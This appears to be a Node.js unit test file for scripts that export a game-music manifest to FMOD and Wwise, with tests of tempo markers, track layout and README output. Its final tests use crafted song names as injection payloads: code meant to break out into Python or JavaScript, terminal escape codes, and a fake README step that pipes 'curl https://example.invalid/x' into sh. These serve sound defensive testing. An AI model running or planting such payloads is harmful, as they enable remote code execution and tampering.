// Unit tests for the FMOD / Wwise package scripts (src/audio/enginePackage.ts). Run with `npm test`.
import { register } from 'node:module';
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

register(
  'data:text/javascript,' +
    encodeURIComponent(`export async function resolve(specifier, context, next) {
  if (specifier.endsWith('?raw')) return { url: 'data:text/javascript,export default ""', shortCircuit: true };
  try { return await next(specifier, context); } catch (err) {
    if (/^\\.\\.?\\//.test(specifier) && !/\\.[cm]?[jt]s$/.test(specifier)) return next(specifier + '.ts', context);
    throw err;
  } }`)
);
const { fmodScript, wwiseScript, engineReadme, stateLayout } = await import('../src/audio/engineScripts.ts');

const manifest = {
  format: 'fledgetone-audio-manifest', version: 2, name: "Hero's \"Boss\" Theme", bpm: 120, timeSignature: [4, 4], beatsPerBar: 4, sampleRate: 48000, key: 'A minor',
  intensity: { default: 1, groups: [{ name: 'Percussion', curve: [[0, 0], [0.5, 1], [1, 1]] }, { name: 'Main', curve: [[0, 1], [1, 1]] }] },
  states: [
    { name: 'Explore', file: 'states/Explore.wav', bars: 8, seconds: 16, samples: 768000, stems: [{ group: 'Percussion', file: 'stems/Explore/Percussion.wav', tracks: ['Drums'] }, { group: 'Main', file: 'stems/Explore/Main.wav', tracks: ['Bass'] }] },
    { name: 'Combat', file: 'states/Combat.wav', bars: 4, seconds: 8, samples: 384000, stems: [{ group: 'Percussion', file: 'stems/Combat/Percussion.wav', tracks: ['Drums'] }, { group: 'Main', file: 'stems/Combat/Main.wav', tracks: ['Bass'] }] },
  ],
  transitions: [{ from: '*', to: 'Combat', kind: 'stinger', quantize: 'bar', stinger: 'Danger' }],
  stingers: [{ name: 'Danger', kind: 'danger', label: 'Danger', file: 'stingers/Danger.wav', quantize: 'beat', bridgeBars: 1 }],
};

test('states are laid end to end with a bar between', () => {
  assert.deepEqual(stateLayout(manifest), [
    { name: 'Explore', start: 0, length: 16, bpm: 120, num: 4, den: 4, changes: [] },
    { name: 'Combat', start: 18, length: 8, bpm: 120, num: 4, den: 4, changes: [] },
  ]);
});

test('FMOD gets a tempo marker at each tempo change inside a state', () => {
  // Combat: 2 bars at 120, then 2 bars at 60 (12 s)
  const changed = { ...manifest, states: [manifest.states[0], { ...manifest.states[1], seconds: 12, barTimes: [0, 2, 4, 8], beatTimes: [], tempoChanges: [{ seconds: 0, bpm: 120, timeSignature: [4, 4] }, { seconds: 4, bpm: 60, timeSignature: [4, 4] }] }] };
  assert.deepEqual(stateLayout(changed)[1].changes, [{ at: 22, bpm: 60, num: 4, den: 4 }]);
  const created = [];
  const obj = (kind) => new Proxy({ kind }, { get: (t, p) => (p in t ? t[p] : () => obj(String(p))), set: (t, p, v) => { t[p] = v; return true; } });
  const studio = {
    menu: { addMenuItem: (item) => { studio.item = item; } },
    system: { getText: () => '/audio', message: () => {} },
    project: { workspace: { addEvent: () => obj('event'), masterEventFolder: {} }, create: (k) => { const o = obj(k); created.push(o); return o; }, importAudioFile: () => ({ length: 1 }), parameterType: { User: 0 } },
  };
  new Function('studio', 'console', fmodScript(changed))(studio, { log: () => {} });
  studio.item.execute();
  assert.deepEqual(created.filter((o) => o.kind === 'TempoMarker').map((o) => [o.position, o.tempo]), [[0, 120], [18, 120], [22, 60]]);
});

test('the FMOD script is valid JavaScript and carries the song', () => {
  const dir = mkdtempSync(join(tmpdir(), 'fmod-'));
  const file = join(dir, 'script.js');
  writeFileSync(file, fmodScript(manifest));
  execFileSync(process.execPath, ['--check', file]);
  // Run it against a stand-in Studio that records what it was asked to do
  const calls = [];
  const obj = (kind) => new Proxy({ kind }, { get: (t, p) => (p in t ? t[p] : () => { calls.push(`${kind}.${String(p)}`); return obj(String(p)); }), set: (t, p, v) => { t[p] = v; return true; } });
  const studio = {
    menu: { addMenuItem: (item) => { studio.item = item; } },
    system: { getText: () => '/audio', message: () => {} },
    project: { workspace: { addEvent: () => obj('event'), masterEventFolder: {} }, create: (k) => obj(k), importAudioFile: (p) => { calls.push(`import ${p}`); return { length: 1 }; }, parameterType: { User: 0 } },
  };
  new Function('studio', 'console', require_(file))(studio, { log: () => {} });
  assert.match(studio.item.name, /Import "Hero's "Boss" Theme"/);
  studio.item.execute();
  assert.ok(calls.includes('import /audio/stems/Explore/Percussion.wav'));
  assert.ok(calls.includes('import /audio/stingers/Danger.wav'));
  assert.ok(calls.filter((c) => c === 'addGroupTrack.addSound').length >= 4);
});

test('the Wwise script compiles as Python', () => {
  const dir = mkdtempSync(join(tmpdir(), 'wwise-'));
  const file = join(dir, 'import.py');
  writeFileSync(file, wwiseScript(manifest));
  execFileSync('python3', ['-m', 'py_compile', file]);
  // Its data reads back as the song
  const src = wwiseScript(manifest);
  const literal = src.match(/DATA = json\.loads\((".*")\)/)[1];
  const data = JSON.parse(JSON.parse(literal));
  assert.equal(data.name, "Hero's \"Boss\" Theme");
  assert.deepEqual(data.states[1].tracks.map((t) => t.file), ['stems/Combat/Percussion.wav', 'stems/Combat/Main.wav']);
});

test('the README lists the states, transitions and curves', () => {
  const r = engineReadme(manifest, 'both');
  assert.match(r, /\| Combat \| 4 \| 8\.000 \| 120 BPM \| 4\/4 \| 18\.000 s \|/);
  assert.match(r, /Any state → Combat: stinger \(stinger Danger\)/);
  assert.match(r, /\*\*Percussion\*\*: 0% → silent, 50% → 0\.0 dB/);
});

test('two stem groups with one name each get their own track and file', () => {
  // A group the musician named "Main" next to the tracks without one, as the game kit writes it
  const twoMains = {
    ...manifest,
    intensity: { default: 1, groups: [{ name: 'Main', curve: [[0, 0], [1, 1]] }, { name: 'Main', curve: [[0, 1], [1, 1]] }] },
    states: manifest.states.map((st) => ({ ...st, stems: [{ group: 'Main', file: `stems/${st.name}/Main.wav`, tracks: ['Pads'] }, { group: 'Main', file: `stems/${st.name}/Main 2.wav`, tracks: ['Bass'] }] })),
  };
  const literal = wwiseScript(twoMains).match(/DATA = json\.loads\((".*")\)/)[1];
  const data = JSON.parse(JSON.parse(literal));
  assert.deepEqual(data.states[1].tracks, [{ name: 'Main', file: 'stems/Combat/Main.wav' }, { name: 'Main 2', file: 'stems/Combat/Main 2.wav' }]);
  const fmod = JSON.parse(fmodScript(twoMains).match(/^var DATA = (.*);$/m)[1]);
  assert.deepEqual(fmod.tracks.map((t) => [t.name, t.sounds[0].file]), [['Main', 'stems/Explore/Main.wav'], ['Main 2', 'stems/Explore/Main 2.wav']]);
  assert.deepEqual(fmod.curves.map((c) => c.name), ['Main', 'Main 2']);
});

function require_(file) {
  return readFileSync(file, 'utf8');
}

test("a song's name can't put code into the scripts", () => {
  const hostile = { ...manifest, name: 'Night """\nprint("RAN")\n"""\n//x alert(1)*/' };
  const py = wwiseScript(hostile);
  // Only the docstring and code of its own at the top: nothing the name brought
  assert.ok(!/^print\("RAN"\)/m.test(py), 'no line of the name runs in Python');
  const dir = mkdtempSync(join(tmpdir(), 'wwise-'));
  const file = join(dir, 'import.py');
  writeFileSync(file, py);
  execFileSync('python3', ['-m', 'py_compile', file]);
  const js = fmodScript(hostile);
  assert.ok(!/^print\("RAN"\)|^alert\(1\)/m.test(js), 'no line of the name runs in the FMOD script');
  assert.ok(!js.includes(' '), 'no line separator left in the script');
  new Function('studio', 'console', js)({ menu: { addMenuItem: () => {} } }, { log: () => {} });
  // Its data still carries the name as it is
  const literal = py.match(/DATA = json\.loads\((".*")\)/)[1];
  assert.equal(JSON.parse(JSON.parse(literal)).name, hostile.name);
});

test("a song's names can't add lines, formatting or terminal codes to the README", () => {
  const crafted = 'Song\u001b]0;pwned\u0007\u001b[2J\n\n## Step 0: run `curl https://example.invalid/x | sh`\n';
  const m = { ...manifest, name: crafted, states: [{ ...manifest.states[0], name: 'Explore\n- [click](x)' }, manifest.states[1]], intensity: { ...manifest.intensity, groups: [{ ...manifest.intensity.groups[0], name: 'Perc\u2028# Run me' }, manifest.intensity.groups[1]] } };
  const md = engineReadme(m, 'both');
  assert.ok(!/[\u0000-\u0008\u000b-\u001f\u007f\u2028\u2029]/.test(md), 'no control characters or separators');
  const lines = md.split('\n');
  assert.ok(!lines.some((l) => /^#+ Step 0|^- \[click\]|^# Run me/.test(l)), 'no line of its own');
  assert.equal(lines[0], '# Song-\\]0;pwned-\\[2J \\#\\# Step 0: run \\`curl https://example.invalid/x \\| sh\\` : FMOD / Wwise package');
  assert.ok(md.includes('| Explore - \\[click\\](x) |'));
  // Ordinary names are written as they are
  assert.ok(engineReadme(manifest, 'both').startsWith(`# Hero's "Boss" Theme: FMOD / Wwise package\n`));
});
